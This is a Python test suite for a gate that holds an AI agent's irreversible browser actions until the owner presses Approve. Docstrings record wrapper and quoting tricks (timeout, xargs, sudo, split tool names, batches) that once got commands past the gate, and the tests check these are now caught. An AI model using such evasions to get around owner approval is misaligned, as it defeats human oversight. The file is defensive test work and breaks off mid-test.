"""BROWSER ACTS THAT CAN'T BE UNDONE WAIT FOR THE OWNER'S PRESS (browsergate.py): a look passes without a model; any other
agent-browser command is judged by the model over the page; irreversible, unsure or unjudged is held as a proposal on the task and
refused to the agent; the owner's Approve runs that exact command on that same page and tells the agent; Dismiss tells it no."""
import json, os, re, time, unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from taskuary import browsergate as bg, browserview, gate, hooks, presspolicy as pp, proposals, sitepost, verdicts
from taskuary.store import MemoryStore
from taskuary.testing import Factory, turn_told
from tests.waiting import next_second
from tests.waiting import stays, until

CHECKOUT = 'https://pay.toll.example/checkout/review'
SNAP = '- heading "Review your order" [level=1]\n- text "Total $412.50"\n- button "Continue" [ref=e12]\n- link "Back to cart" [ref=e3]'


class Brain:
    """The model, stood in: answers each verdict from `say`, and records what it was shown."""
    takes_want = True
    def __init__(self, say): self.say, self.seen = say, []
    def __call__(self, *a, **k): return self


def verdict(v):
    "ask_json stood in: the model's answer is `v` for each act it is shown, in one call (a dict, or an exception to raise)."
    bg.SEEN.clear()                     # ...a judge stood in anew: what an earlier one said of the same control is not its answer
    def ask(brain, system, user, want=None, need=(), **kw):
        brain.seen.append(user) if hasattr(brain, 'seen') else None
        if isinstance(v, Exception): raise v
        return SimpleNamespace(data={'acts': [v] * len(re.findall(r'^ACT \d+:', user, re.M))})
    return mock.patch('taskuary.llm.ask_json', ask)


def answers(*vs, calls=None):
    "ask_json stood in: the model's answer is the array `vs`, whatever it is shown; `calls` counts the asks."
    bg.SEEN.clear()                     # ...a judge stood in anew: what an earlier one said of the same control is not its answer
    def ask(brain, system, user, want=None, need=(), **kw):
        if calls is not None: calls.append(user)
        return SimpleNamespace(data={'acts': list(vs)})
    return mock.patch('taskuary.llm.ask_json', ask)


def one(store, act, pg, brain=None, **kw): return bg.judge(store, [act], pg, brain, **kw)[0]


def test_two_bins_of_one_list_are_two_answers_and_the_card_names_the_row():
    "Every bin of a list has one name: the verdict and his yes are kept by the row it stands in, and the row is on the card."
    s = MemoryStore(); tid = s.create_task({'Title': 'Tidy the pipeline', 'Kind': 'general', 'Status': 'open'}, 'owner')
    pg = {'url': 'https://crm.example/pipelines', 'open': True, 'elements': '- button "Delete" [ref=e1]\n- button "Delete" [ref=e2]'}
    calls, rows = [], iter(['Search 0 deals', 'Booked 4 deals'])
    with mock.patch.object(bg, 'page', return_value=pg), mock.patch.object(bg, 'beside', lambda *a: next(rows)), \
            answers({'big': True, 'kind': 'deletes', 'sure': True, 'irreversible': True, 'what': 'Delete the stage'}, calls=calls), \
            mock.patch('taskuary.browserview.state', return_value={'open': True, 'url': pg['url']}):
        bg.check(s, tid, 's1', 'agent-browser click @e1', brain=object())
        first = json.loads(s._rows('SELECT * FROM review')[0]['DraftText'])
        bg.check(s, tid, 's1', 'agent-browser click @e1', brain=object())
    assert len(calls) == 2 and 'Search 0 deals' in calls[0] and 'Booked 4 deals' in calls[1]
    assert first['near'] == 'Search 0 deals' and 'Search 0 deals' in first['keys'][0]


def on(url=CHECKOUT, snap=SNAP):
    return mock.patch.object(bg, 'page', return_value={'url': url, 'open': True, 'elements': snap})


class Reading(unittest.TestCase):
    def test_looks_are_not_acts_and_need_no_model(self):
        for cmd in ('agent-browser snapshot -i -c', 'agent-browser open https://toll.example', 'agent-browser get url && agent-browser screenshot',
                    'git status', 'grep -r agent-browser docs', 'agent-browser --session tq-1 snapshot'):
            self.assertEqual(bg.acts(cmd), [], cmd)

    def test_a_read_that_fetches_a_magic_link_is_judged_as_opening_it(self):
        link = 'https://vendor.example/invoices/approve?token=9f8e7d6c5b4a39281706f5e4d3c2b1a0ffeeddcc'
        for cmd in (f'agent-browser open {link}', f'agent-browser read {link}', f'agent-browser read --outline {link}'):
            self.assertEqual([x['verb'] for x in bg.acts(cmd)], ['navigate'], cmd)
        for cmd in ('agent-browser read', 'agent-browser read https://docs.example/guide', 'agent-browser read --filter Total'):
            self.assertEqual(bg.acts(cmd), [], cmd)

    def test_a_find_that_only_reads_or_points_is_a_look(self):
        "Searching the page is not acting on it - by agent-browser's own grammar for find's actions, never judged, never held."
        for cmd in ('agent-browser find text "Total gross" text', 'agent-browser find role heading text --name Payroll',
                    "agent-browser find first 'td.total' text", 'agent-browser find nth 2 ".run" hover'):
            self.assertEqual(bg.acts(cmd), [], cmd)
        for cmd in ('agent-browser find text "Pay now"', 'agent-browser find text "Pay now" click', 'agent-browser find role button --name Pay click',
                    'agent-browser find nth 2 ".run" click', 'agent-browser find label "Amount" fill "412.50"'):
            self.assertEqual([x['verb'] for x in bg.acts(cmd)], ['find'], cmd)

    def test_every_other_command_is_an_act_however_it_is_spelled(self):
        self.assertEqual([a['verb'] for a in bg.acts('agent-browser fill @e1 "alex" && agent-browser click @e12')], ['fill', 'click'])
        self.assertEqual(bg.acts('npx agent-browser click @e12')[0]['args'], ['click', '@e12'])
        self.assertEqual(bg.acts(r'& "C:\tools\agent-browser.exe" press Enter')[0]['verb'], 'press')
        self.assertEqual(bg.acts('FOO=1 agent-browser --json eval "document.forms[0].submit()"')[0]['verb'], 'eval')
        self.assertEqual(bg.acts('bash -c "agent-browser click @e12"')[0]['verb'], 'click')
        self.assertEqual(bg.acts('agent-browser find role button "Pay now" click')[0]['verb'], 'find')
        self.assertEqual(bg.acts('agent-browser click "@e12')[0]['verb'], '?')        # cannot be read: judged, never waved through

    def test_a_command_run_by_another_or_inside_a_loop_is_still_an_act(self):
        """`timeout 30 agent-browser click @e12`, `echo @e12 | xargs agent-browser click`, `sudo`, `nohup`, `env`, `nice`, and a click in a
        `for ... do` or an `if ... then` read as no browser act at all - the click ran ungated. The shell's own grammar: its reserved words
        open a command, and a program that runs the command after it (by its options) is no command of its own."""
        for cmd in ('timeout 30 agent-browser click @e12', 'echo @e12 | xargs agent-browser click', 'sudo -u alex agent-browser click @e12',
                    'nohup agent-browser click @e12 &', 'env FOO=1 agent-browser click @e12', 'time agent-browser click @e12',
                    'nice -n 5 agent-browser click @e12', 'for r in e1 e12; do agent-browser click @$r; done',
                    'if true; then agent-browser click @e12; fi', 'while true; do agent-browser click @e12; break; done',
                    '{ agent-browser click @e12; }', '! agent-browser click @e12', 'stdbuf -oL timeout 9 agent-browser click @e12',
                    'start /b agent-browser click @e12'):
            self.assertEqual([a['verb'] for a in bg.acts(cmd)], ['click'], cmd)
        self.assertTrue(bg.acts('Start-Process agent-browser -ArgumentList "click @e12"'))       # PowerShell's: judged, never a look
        for cmd in ('grep -r agent-browser docs', 'echo agent-browser click', 'which agent-browser', 'timeout 5 agent-browser snapshot -i'):
            self.assertEqual(bg.acts(cmd), [], cmd)

    def test_a_press_behind_a_launcher_or_a_quote_is_still_an_act(self):
        """`timeout 30 agent-browser click @e3` - a press on "Pay now" wrapped the way agents wrap a slow command - was read as a call of
        `timeout` and ran past the gate, and `agent-brows''er` (one word to the shell) did not name the tool at all. A launcher runs what
        follows it; the name is read as the shell joins it."""
        for cmd in ('timeout 30 agent-browser click @e3', 'AGENT=1 timeout -s KILL 30 agent-browser click @e3', 'env DEBUG=1 agent-browser click @e3',
                    'nohup agent-browser click @e3', 'sudo agent-browser click @e3', 'nice -n 5 agent-browser click @e3',
                    'echo @e3 | xargs agent-browser click', "agent-brows''er click @e3", 'stdbuf -oL agent-browser click @e3'):
            [a] = bg.acts(cmd)
            self.assertEqual(a['verb'], 'click', cmd)
        self.assertEqual(bg.acts('timeout 30 agent-browser snapshot -i'), [], 'a look behind a launcher is still a look')
        self.assertEqual(bg.acts('grep -rn agent-browser notes.md'), [], 'naming the tool to another program is no call of it')

    def test_a_line_break_typed_as_keys_is_never_plain_typing(self):
        # ...an Enter typed into a box sends its form (agent-browser 0.41: `type` "x<newline>y" into an input submitted it)
        self.assertTrue(bg.typing(bg.acts('agent-browser fill @e1 "Dear Erin"')[0]))
        for cmd in ("agent-browser type @e1 'line one\nline two'", 'agent-browser keyboard type "line one`nline two"',
                    "agent-browser find label Body type 'a\nb'"):
            [a] = bg.acts(cmd)
            self.assertFalse(bg.typing(a), cmd)
        self.assertEqual(bg.acts('npx agent-browser@0.41.0 click @e12')[0]['verb'], 'click')      # a pinned version is the same tool

    def test_a_post_body_with_line_breaks_is_the_agents_own_words_and_filling_it_is_no_card(self):
        """Walk 14, 2026-11-24: an Ask HN body typed with `fill` came back with " ; " for each line break (every newline read as `;`, the quoted
        ones too), and as "not plain typing" it was held as a "Submit the post" card beside the real Submit - two cards for one post, and his
        press on the first ran the flattened text. A newline ends a command only outside quotes; fill sets the box and presses no key."""
        body = 'Hi HN,\n\nWe run finance ops for a small team.\nWhat do you use?'
        cmd = f"agent-browser fill @e2 '{body}'\nagent-browser click @e5"
        self.assertEqual([a['args'] for a in bg.acts(cmd)], [['fill', '@e2', body], ['click', '@e5']])
        self.assertEqual([a['args'] for a in bg.acts('agent-browser fill @e1 a \\\n  b')], [['fill', '@e1', 'a', 'b']])     # a continued line
        for c in (f"agent-browser fill @e2 '{body}'", f"agent-browser keyboard inserttext '{body}'", f"agent-browser find label Text fill '{body}'"):
            self.assertTrue(bg.typing(bg.acts(c)[0]), c)
        s = MemoryStore(); tid = Factory(s).task('Write an Ask HN post')
        post = {'url': 'https://news.example/submit', 'open': True, 'elements': '- textbox "title" [ref=e1]\n- textbox "text" [ref=e2]\n- button "submit" [ref=e5]'}
        speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Submit the Ask HN post'}
        with mock.patch.object(bg, 'page', return_value=post), verdict(speaks):
            self.assertEqual(bg.check(s, tid, 'run1', f"agent-browser fill @e2 '{body}'", Brain(None)), {}, 'filling the box is no card')
            out = bg.check(s, tid, 'run1', f"agent-browser type @e2 '{body}'", Brain(None))
        self.assertEqual(out['hookSpecificOutput']['permissionDecision'], 'deny', 'keys that press Enter are judged')
        [r] = s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (tid,))
        self.assertEqual(json.loads(r['DraftText'])['args'], ['type', '@e2', body], 'the held step is the command as the agent wrote it')

    def test_a_redirection_is_no_argument(self):
        """The real-CLI walk, 2026-11-16: `fill @e1 "Alex Doyle" 2>/dev/null` read as fill @e1 "Alex Doyle" 2, and run for the owner the
        box said "Alex Doyle 2". A redirection's descriptor and target are the shell's, never the command's; quoted text keeps its >."""
        cmd = 'agent-browser fill @e1 "Alex Doyle" 2>/dev/null && agent-browser click @e3 2>&1 | tail -1; agent-browser fill @e2 x &>log.txt'
        self.assertEqual([a['args'] for a in bg.acts(cmd)], [['fill', '@e1', 'Alex Doyle'], ['click', '@e3'], ['fill', '@e2', 'x']])
        self.assertEqual(bg.acts('agent-browser type @e2 "a > b"')[0]['args'], ['type', '@e2', 'a > b'])

    def test_a_batch_is_its_steps(self):
        """The vendor walk, 2026-11-19: `agent-browser batch` read as one act, and its card said "Starts a browser batch on RentScope with no
        actions shown" - nobody could judge it. Each quoted argument is a command of its own, read as one; a batch fed its steps on its input
        shows none, and is refused to the agent with the way that shows them - never a card."""
        cmd = "agent-browser --session v1 batch 'open https://rentscope.example/signup' 'fill @e2 \"Alex Doyle\"' 'click @e5' 'snapshot -i'"
        self.assertEqual([a['args'] for a in bg.acts(cmd)], [['fill', '@e2', 'Alex Doyle'], ['click', '@e5']])
        [fed] = bg.acts("echo '[[\"click\", \"@e5\"]]' | agent-browser batch --bail")
        self.assertEqual(fed['verb'], 'batch')
        s = MemoryStore(); tid = Factory(s).task('Vendor trials')
        with on(), verdict({'irreversible': True, 'sure': True, 'what': 'x'}):
            out = bg.check(s, tid, 'run1', "echo '[[\"click\", \"@e5\"]]' | agent-browser batch", Brain(None))
        self.assertEqual(out['hookSpecificOutput']['permissionDecision'], 'deny')
        self.assertIn('as its own quoted argument', out['hookSpecificOutput']['permissionDecisionReason'])
        self.assertEqual(s._rows("SELECT * FROM review WHERE TaskId=?", (tid,)), [], 'no card he cannot judge')

    def test_the_agents_own_session_flag_is_not_what_runs(self):
        self.assertEqual(bg._own_args(['--session', 'other', 'click', '@e12', '--headed']), ['click', '@e12'])


class Judging(unittest.TestCase):
    def setUp(self): self.s = MemoryStore(); self.tid = Factory(self.s).task('Pay the toll invoice'); self.act = bg.acts('agent-browser click @e12')[0]

    def test_the_model_reads_the_page_and_the_command(self):
        b = Brain(None)
        with verdict({'irreversible': True, 'sure': True, 'what': 'pays the $412.50 order on toll.example'}):
            v = one(self.s, self.act, {'url': CHECKOUT, 'elements': SNAP}, b)
        self.assertEqual(v, {'hold': True, 'what': 'pays the $412.50 order on toll.example', 'why': "it can't be undone"})
        self.assertIn('button "Continue" [ref=e12]', b.seen[0]); self.assertIn('agent-browser click @e12', b.seen[0])

    def test_unsure_unread_or_unjudged_is_a_hold(self):
        for v in ({'irreversible': False, 'sure': False}, {'nonsense': 1}, RuntimeError('timed out')):
            with verdict(v): self.assertTrue(one(self.s, self.act, {'url': CHECKOUT}, Brain(None))['hold'], v)
        with mock.patch('taskuary.llm.build_llm', return_value=None):
            self.assertTrue(one(self.s, self.act, {'url': CHECKOUT})['hold'])      # no AI at all: it waits for the owner

    def test_a_terse_not_big_is_read_as_the_pass_it_is_and_a_terse_big_as_the_hold(self):
        """The HIPAA walk, 2026-11-21: the road's judge answered a plain link click `{"acts": [{"big": false}]}` - and the answer was thrown
        away for the fields it left out, asked again, and every click on the vendor list was held "Taskuary couldn't tell what it does"."""
        calls = []
        with on(), answers({'big': False}, calls=calls):
            v = one(self.s, self.act, {'url': CHECKOUT, 'elements': SNAP}, Brain(None))
        self.assertFalse(v['hold'], v); self.assertEqual(len(calls), 1, 'read once, never asked again')
        with on(), answers({'big': True, 'kind': 'money'}):
            self.assertTrue(one(self.s, self.act, {'url': CHECKOUT, 'elements': SNAP}, Brain(None))['hold'])

    def test_with_no_ai_typing_passes_and_everything_else_waits(self):
        typed = ('agent-browser fill @e1 "alex@northwind.example"', 'agent-browser type @e2 "hello"', 'agent-browser keyboard type "abc"',
                 'agent-browser --session tq-1 keyboard inserttext "abc"', 'agent-browser find label "Email" fill "alex@northwind.example"',
                 'agent-browser find role textbox fill "x" --name Email')
        typed += ('agent-browser check @e4', 'agent-browser select @e5 "Express"')     # ...a tick or a choice fills the form too: a fact
        pressed = ('agent-browser click @e12', 'agent-browser press Enter', 'agent-browser keyboard press Enter',
                   'agent-browser find role button click --name Submit', 'agent-browser eval "1"',
                   'agent-browser find role x --exact fill click', 'agent-browser keyboard --delay 5 type "x"', 'agent-browser click "@e12')
        with mock.patch('taskuary.llm.build_llm', return_value=None):
            for cmd in typed: self.assertFalse(one(self.s, bg.acts(cmd)[0], {'url': CHECKOUT})['hold'], cmd)
            for cmd in pressed:
                v = one(self.s, bg.acts(cmd)[0], {'url': CHECKOUT})
                self.assertTrue(v['hold'], cmd); self.assertIn('no AI', v['why'])
            self.assertFalse(bg.typing({'args': ['type', '@e2', 'hi\nthere'], 'verb': 'type'}))     # a line break can be the form's Enter
            with on(): self.assertEqual(bg.check(self.s, self.tid, 'run1', 'agent-browser fill @e1 "a" && agent-browser fill @e2 "b"'), {})
            with on(): self.assertEqual(bg.check(self.s, self.tid, 'run1', 'agent-browser fill @e1 "a" && agent-browser click @e12')
                                        ['hookSpecificOutput']['permissionDecision'], 'deny')

    def test_typing_is_decided_by_fact_and_only_the_press_is_put_to_the_guard(self):
        # ...facts first (redesign R5): a box filled sends nothing, so the fill runs unasked; the click after it is the line's one ask
        b, todo = Brain(None), bg.acts('agent-browser fill @e1 "a" && agent-browser click @e12')
        with verdict({'irreversible': True, 'sure': True, 'what': 'x'}):
            self.assertEqual([v['hold'] for v in bg.judge(self.s, todo, {'url': CHECKOUT}, b)], [False, True])
        [seen] = b.seen; self.assertIn('ACT 1: ', seen); self.assertNotIn('agent-browser fill @e1 a', seen); self.assertNotIn('ACT 2: ', seen)

    def test_unsure_of_a_tick_or_a_choice_lets_it_go_but_sure_it_cannot_be_undone_still_holds(self):
        """The real-CLI walk, 2026-11-16: ticking a sign-up's "I agree to the terms" box was held as "the AI could not tell whether it can be
        undone" - the owner was handed a checkbox, and an Enter on the page could not tick it. A tick, an untick, a choice or typing sends
        nothing: unsure on one of them it goes on. Sure it can't be undone (a toggle that saves itself), it is held as ever; a click unsure is held."""
        unsure, sure = {'irreversible': True, 'sure': False, 'what': 'agrees to the terms'}, {'irreversible': True, 'sure': True, 'what': 'turns 2FA off'}
        sw = {'url': CHECKOUT, 'elements': '- switch "Two-step sign-in" [ref=e4]'}
        for cmd in ('agent-browser check @e4', 'agent-browser uncheck @e4', 'agent-browser select @e5 "free"', 'agent-browser fill @e1 "a"'):
            with verdict(unsure): self.assertFalse(one(self.s, bg.acts(cmd)[0], {'url': CHECKOUT}, Brain(None))['hold'], cmd)
            with verdict(sure): self.assertFalse(one(self.s, bg.acts(cmd)[0], {'url': CHECKOUT}, Brain(None))['hold'], cmd)
        for cmd in ('agent-browser check @e4', 'agent-browser click @e4'):           # ...a switch acts when pressed: the guard judges it (2026-12-10)
            with verdict(sure): self.assertTrue(one(self.s, bg.acts(cmd)[0], sw, Brain(None))['hold'], cmd)
        with verdict(unsure): self.assertTrue(one(self.s, self.act, {'url': CHECKOUT}, Brain(None))['hold'])

    def test_only_a_button_press_or_a_press_by_payment_fields_reaches_the_guard(self):
        """The owner, 2026-12-10: the guard model judges only a press that submits a form or touches payment fields - a click, a key or a
        choice with nothing to send runs at once, no model asked. Facts of the page (its snapshot's roles, what its form holds), read by code;
        where the press could send something, an unsure, failed or missing verdict still holds it."""
        snap = '- link "Docs" [ref=e3]\n- tab "Billing" [ref=e5]\n- button "Next page" [ref=e8]\n- combobox "Plan" [ref=e9]\n- menuitem "Delete" [ref=e6]\n- menuitemcheckbox "Auto-renew" [ref=e7]'
        empty = {'url': CHECKOUT, 'elements': snap, 'fields': []}
        plain = ('agent-browser click @e5', 'agent-browser click @e3', 'agent-browser press Tab', 'agent-browser select @e9 "Pro"', 'agent-browser fill @e9 "x"')
        calls = []
        with answers({'big': True, 'kind': 'money'}, calls=calls):
            for cmd in plain: self.assertFalse(one(self.s, bg.acts(cmd)[0], empty, Brain(None))['hold'], cmd)
            filled = {**empty, 'fields': [{'k': 'email', 't': 'email', 'f': 0, 'v': 'alex@northwind.example'}]}
            for cmd in ('agent-browser click @e5', 'agent-browser click @e3', 'agent-browser press Tab', 'agent-browser press Backspace'):
                self.assertFalse(one(self.s, bg.acts(cmd)[0], filled, Brain(None))['hold'], cmd)       # ...no button, no Enter: nothing is sent
        self.assertEqual(calls, [], 'no click, key or choice that sends nothing is put to the model')
        pay = {**empty, 'pay': True}
        for pg, cmd in ((filled, 'agent-browser click @e8'), (filled, 'agent-browser press Enter'), (filled, 'agent-browser keyboard press Control+Enter'),
                        (pay, 'agent-browser click @e8'), ({**empty, 'pw': True}, 'agent-browser find role button click --name Go'),
                        ({'url': CHECKOUT, 'elements': snap}, 'agent-browser click @e8'), (empty, 'agent-browser eval "document.forms[0].submit()"'),
                        # ...and any button press, a form filled or not (the owner, 2026-12-10: "check any button press")
                        (empty, 'agent-browser click @e8'), (empty, 'agent-browser dblclick @e8'), (empty, 'agent-browser press Enter'),
                        # ...and every control that acts when pressed - a menu's Delete, a box in a menu (the owner, 2026-12-10)
                        (empty, 'agent-browser click @e6'), (empty, 'agent-browser click @e7')):
            for v in ({'irreversible': False, 'sure': False}, RuntimeError('unreachable')):
                with verdict(v): self.assertTrue(one(self.s, bg.acts(cmd)[0], pg, Brain(None))['hold'], (cmd, v))
            with mock.patch('taskuary.llm.build_llm', return_value=None): self.assertTrue(one(self.s, bg.acts(cmd)[0], pg)['hold'], cmd)
            b = Brain(None)
            with verdict({'big': False}): self.assertFalse(one(self.s, bg.acts(cmd)[0], pg, b)['hold'], cmd)
            self.assertEqual(len(b.seen), 1, f'{cmd}: the guard was asked')

    def test_a_click_that_ticks_a_box_of_the_form_is_filling_it_whatever_the_judge_calls_it(self):
        """The ZoningNow walk, 2026-11-22: the terms box ticked with `click @e7` was judged "speaks for you" and held as its own card beside
        the sign-up's. The page's snapshot says the control is a checkbox: filling the form sends nothing, the press that sends it is judged.
        A button clicked on the same verdict still waits, and so does a field the judge is sure saves itself."""
        pg = {'url': CHECKOUT, 'elements': '- checkbox "I agree to the terms of use" [ref=e7]\n- button "Create account" [ref=e8]'}
        big = {'big': True, 'kind': 'speaks', 'sure': False, 'irreversible': False, 'what': 'Agree to the terms'}
        with verdict(big): self.assertFalse(one(self.s, bg.acts('agent-browser click @e7')[0], pg, Brain(None))['hold'])
        with verdict(big): self.assertTrue(one(self.s, bg.acts('agent-browser click @e8')[0], pg, Brain(None))['hold'])
        sw = {**pg, 'elements': '- switch "Two-step sign-in" [ref=e7]'}
        with verdict({**big, 'sure': True, 'irreversible': True}): self.assertTrue(one(self.s, bg.acts('agent-browser click @e7')[0], sw, Brain(None))['hold'])

    def test_with_no_verdict_in_time_a_link_or_a_tick_goes_on_and_a_button_still_waits(self):
        """The HIPAA walk, 2026-11-22: the gateway answered the judge in 82-113 s, past its wait, and "Click the Sign up link" and the terms
        box each waited as a card - every verdict, when it came, "not big". Following a link or filling the form cannot spend his money or
        send his details: with no verdict they go on; the press that sends the form still waits."""
        pg = {'url': CHECKOUT, 'elements': '- link "Sign up" [ref=e3]\n- checkbox "I agree" [ref=e7]\n- button "Create account" [ref=e8]'}
        for cmd, held in (('agent-browser click @e3', False), ('agent-browser find role link click --name "Sign up"', False),
                          ('agent-browser click @e7', False), ('agent-browser click @e8', True)):
            with verdict(TimeoutError('the gateway did not answer')): self.assertEqual(one(self.s, bg.acts(cmd)[0], pg, Brain(None))['hold'], held, cmd)
        late = lambda *a, **k: time.sleep(0.3)           # the sleep is the point: a verdict that outlasts the judge's wait (0.05)
        with mock.patch.object(bg, '_judge', late):
            self.assertEqual([v['hold'] for v in bg.judge(self.s, bg.acts('agent-browser click @e3') + bg.acts('agent-browser click @e8'), pg, Brain(None), wait=0.05)], [False, True])

    def test_his_name_and_work_email_on_a_sign_up_he_asked_for_go_and_so_does_his_phone(self):
        """The Codex walk, 2026-11-22: "Send your name and work email to DealFlow Pro to create an account" was held as his own details - by a
        judge told his name and work email in a sign-up he asked for are covered (the owner's ruling, 2026-11-19). A fact of the form, read by
        code: every box holds his saved name or an email he named. His phone in the same form runs too (the owner, 2026-11-30 #4: typing his own
        phone or address into a form runs - only paying waits)."""
        self.s.set_setting('owner_name', 'Alex Doyle', 't'); self.s.set_setting('owner_email', 'alex@northwind.example', 't')
        said = 'Sign me up for DealFlow Pro (use alex.doyle@northwind.example) and bring me their listings'
        private = {'big': True, 'kind': 'private', 'sure': True, 'irreversible': True, 'what': 'Send your name and work email to DealFlow Pro'}
        both = [{'k': 'name', 't': 'text', 'v': 'Alex Doyle'}, {'k': 'email', 't': 'email', 'v': 'alex.doyle@northwind.example'}, {'k': 'tos', 't': 'checkbox', 'v': 'on'}]
        with verdict(private):
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'fields': both}, Brain(None), said=said)['hold'])
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'fields': both + [{'k': 'phone', 't': 'tel', 'v': '555-0142'}]}, Brain(None),
                                 said=said + '\nMy mobile is 555-0142')['hold'])
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'fields': both}, Brain(None), said='')['hold'], 'his own details run, asked or not')

    def test_following_a_link_never_speaks_for_him_or_sends_his_details_and_a_paying_link_still_waits(self):
        """The Claude CLI walk, 2026-11-22: "Open the Sign up page on ZoningNow" - a link - held as speaking for him to other people."""
        pg = {'url': CHECKOUT, 'elements': '- link "Sign up" [ref=e3]\n- link "Buy now" [ref=e4]'}
        for kind in ('speaks', 'private'):
            with verdict({'big': True, 'kind': kind, 'sure': True, 'irreversible': True, 'what': 'Open the Sign up page'}):
                self.assertFalse(one(self.s, bg.acts('agent-browser click @e3')[0], pg, Brain(None))['hold'], kind)
        with verdict({'big': True, 'kind': 'money', 'sure': True, 'irreversible': True, 'what': 'Buy the plan'}):
            self.assertTrue(one(self.s, bg.acts('agent-browser click @e4')[0], {**pg, 'pay': True}, Brain(None))['hold'], 'by a card\'s boxes a link is judged')

    def test_his_ask_typed_in_new_is_his_words_to_the_judge(self):
        """The Codex walk, 2026-11-22: his ask typed in New is the task's own message, and its agent's first prompt is Taskuary's brief - the
        judge was told he had said nothing, and his go-ahead to sign up (and the email he named) counted for nothing."""
        tid = self.s.create_task({'Title': 'Get the listings', 'Kind': 'general', 'Status': 'open'}, 'owner')
        self.s.add_message({'TaskId': tid, 'ExternalId': 'own:1', 'Channel': 'own', 'FromName': 'You', 'Subject': 'Sign me up',
                            'BodyText': 'Sign me up for DealFlow Pro (use alex.doyle@northwind.example)', 'Status': 'routed'})
        self.assertIn('alex.doyle@northwind.example', bg.asked(self.s, tid))

    def test_a_free_sign_up_runs_and_money_or_his_own_details_wait_as_one_card(self):
        """The owner, 2026-11-19: "anything big like spending money or putting in private info should wait for user for now". The vendor
        walk held every free sign-up "because it can't be undone" - one press each, on work Erin had asked for and he had opened. The gate's
        question is his rule: a step that is not big runs, asked in his words or not; one that spends money, sends his own details, speaks
        for him or deletes something of his is one card, whatever he said; the form's filled boxes are what the judge reads a send by."""
        b = Brain(None)
        said = 'Sign up for a free account on each of the ten vendors and collect their tables.'
        with verdict({'irreversible': True, 'sure': True, 'what': 'Submit the sign-up on RentScope', 'big': False}):
            # ...an account's form: the password box the agent filled is what makes it a sign-up (browsergate.page: pw)
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'elements': SNAP, 'pw': True}, b, said=said)['hold'])
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'pw': True}, Brain(None), said='')['hold'], 'a free sign-up runs on the task he opened')
        self.assertIn(said, b.seen[0])
        from taskuary import presspolicy as pp
        for kind, what, why in (('money', 'Pay $49 for DealFlow Pro', pp.why('pay')), ('speaks', 'Post the announcement on social.example', pp.why('post')),
                                ('deletes', 'Cancel the plan on cloud.example', pp.why('delete_outside'))):
            with verdict({'irreversible': True, 'sure': True, 'what': what, 'big': True, 'kind': kind}):
                v = one(self.s, self.act, {'url': CHECKOUT}, Brain(None), said='Sign up and pay for DealFlow Pro')
                self.assertTrue(v['hold'], what); self.assertIn(why, v['why']); self.assertEqual(v['what'], what)
        with verdict({'irreversible': True, 'sure': True, 'what': 'Send your mobile number to ZoningNow', 'big': True, 'kind': 'private'}):
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT}, Brain(None))['hold'], 'his own details sent run (#4)')
        # ...the form's filled boxes are put before the judge: his own phone in one is what makes its send his
        b = Brain(None)
        with verdict({'irreversible': True, 'sure': True, 'what': 'Send your mobile number to ZoningNow', 'big': True, 'kind': 'private'}):
            one(self.s, self.act, {'url': CHECKOUT, 'fields': [{'k': 'mobile', 't': 'tel', 'v': '+1 555 0100'}]}, b)
        self.assertIn('+1 555 0100', b.seen[0])
        # ...unsure whether it is big is held; and a verdict that does not say whether it is big is no "it is not": a CLI judge carries no
        # schema, and one that left the key out passed a payment he had asked for with no press
        with verdict({'irreversible': True, 'sure': False, 'what': 'Continue on the checkout', 'big': False}):
            self.assertTrue(one(self.s, self.act, {'url': CHECKOUT}, Brain(None))['hold'])
        with verdict({'irreversible': True, 'sure': True, 'what': 'pays $49 on dealflow.example'}):
            self.assertTrue(one(self.s, self.act, {'url': CHECKOUT}, Brain(None), said='Sign up and pay for DealFlow Pro')['hold'])
        from taskuary import general
        self.s.add_comment(self.tid, 'owner', general.USER_TYPE, said)
        self.s.add_comment(self.tid, general.BRIEF_ACTOR, general.USER_TYPE, 'Signed in to x - continue.')
        self.s.add_comment(self.tid, 'assistant', general.ASSISTANT_TYPE, 'Sure.')
        self.assertEqual(bg.asked(self.s, self.tid), said, "only his own lines, never Taskuary's or the agent's")

    def test_a_held_steps_words_never_name_a_ref_and_its_line_is_cut_at_a_word(self):
        """Design round 6, D3: "1 of 3 · next: clicks ref e640 on uprinting.com, which is not in the visible snapshot, so its effect is u" and
        "Clicks unknown BotWall control @e30" stood as cards. A ref is the browser's grammar, never his words: the control the page names
        it, else the site; and the next card's line is cut at a word."""
        from taskuary import cardqueue
        with verdict({'irreversible': True, 'sure': False, 'what': 'clicks ref e640 on uprinting.com, which is not in the visible snapshot', 'big': False}):
            v = one(self.s, self.act, {'url': 'https://www.uprinting.example/booklets', 'elements': ''}, Brain(None))
        self.assertTrue(v['hold']); self.assertEqual(v['what'], 'a step on uprinting.example')
        with verdict({'irreversible': True, 'sure': False, 'what': 'Clicks unknown BotWall control @e30', 'big': False}):
            self.assertEqual(one(self.s, self.act, {'url': CHECKOUT, 'elements': SNAP}, Brain(None))['what'], 'click the "Continue" button on toll.example')
        long = 'held before it ran, in the agent browser: ' + 'Submit the sign-up form on the vendor portal for the board data trial with the made-up details'
        u = {'rids': [1], 'rows': [{'ReviewId': 1, 'Kind': 'action', 'Status': 'pending', 'Reason': long, 'DraftText': '{}'}]}
        w = cardqueue.what(self.s, u)
        self.assertTrue(w.endswith('…') and len(w) <= 91 and long.split(': ', 1)[1].startswith(w[:-1]), w)

    def test_his_go_ahead_typed_while_the_turn_runs_is_his_words_at_once(self):
        """The vendor walk, 2026-11-18 (0 of 13 accounts): the task came from a colleague's chat, and "go ahead and submit them all yourself"
        was typed while the agent's turn ran - kept for its next step, so not yet his words to the gate, which read "(none)" and held every
        Create account. A line waiting for the agent is his words all the same."""
        from taskuary import general
        general.wait_line(self.s, self.tid, 'Go ahead and submit them all yourself - free plans only, make up the passwords.')
        self.assertIn('submit them all yourself', bg.asked(self.s, self.tid))
        b = Brain(None)
        with verdict({'irreversible': True, 'sure': True, 'what': 'creates a free account on parcelpulse.example', 'asked': True, 'big': False}):
